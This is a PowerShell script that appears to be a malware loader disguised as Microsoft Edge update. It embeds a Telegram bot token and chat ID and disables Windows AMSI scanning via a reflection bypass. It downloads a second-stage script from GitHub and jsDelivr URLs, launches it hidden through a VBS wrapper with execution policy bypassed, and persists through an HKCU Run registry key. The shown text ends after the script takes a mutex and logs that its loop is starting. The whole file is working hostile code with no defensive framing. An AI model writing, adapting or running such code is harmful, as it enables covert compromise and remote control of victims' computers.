$TOK  = '9181149742:AAH1St2BXhpRxURps_cwvKVWnoSz-_-g_Gc'
$CHAT = '8850750237'
$dir  = "$env:LOCALAPPDATA\Microsoft\EdgeUpdate"
$self = "$dir\b.txt"
$vbs  = "$dir\upd.vbs"
$off  = "$dir\.o"
$LOG  = "$env:TEMP\beacon.log"
$SRC  = @('https://raw.githubusercontent.com/leorik13-booba/static/main/checkon.ps1',
          'https://cdn.jsdelivr.net/gh/leorik13-booba/static@main/checkon.ps1')

$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference    = 'SilentlyContinue'

function L($m) { "$(Get-Date -f HH:mm:ss) $m" | Add-Content $LOG; Write-Host $m }
L "arranque pid=$PID existe_self=$(Test-Path $self)"

$B = "`$a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils');`$a.GetField('amsiInitFailed','NonPublic,Static').SetValue(`$null,`$true);"

if (-not (Test-Path $self)) {
    $c = $null
    foreach ($s in $SRC) {
        try { $x = (New-Object Net.WebClient).DownloadString($s) } catch { L "err $s"; continue }
        if ($x -and $x.Length -gt 200 -and $x -match 'EdgeUpd9') { $c = $x; break }
        L "descartado $s len=$($x.Length)"
    }
    if (-not $c) { L 'sin contenido, aborto'; return }
    try {
        New-Item -ItemType Directory -Force $dir | Out-Null
        $c | Set-Content $self -Encoding UTF8
        $tpl = 'CreateObject("WScript.Shell").Run "powershell -NoP -W Hidden -Ep Bypass -c ""{0}iex (gc ''{1}'' -Raw)""",0'
        Set-Content $vbs ($tpl -f $B, $self)
        New-ItemProperty 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name 'EdgeUpdate' `
            -Value "wscript.exe `"$vbs`"" -PropertyType String -Force | Out-Null
        Start-Process wscript.exe $vbs
        L 'instalado'
    } catch { L "ERROR install :: $_" }
    return
}

$mtx = New-Object Threading.Mutex($false, 'EdgeUpd9')
if (-not $mtx.WaitOne(0)) { L 'mutex ocupado'; exit }
L 'loop arriba'
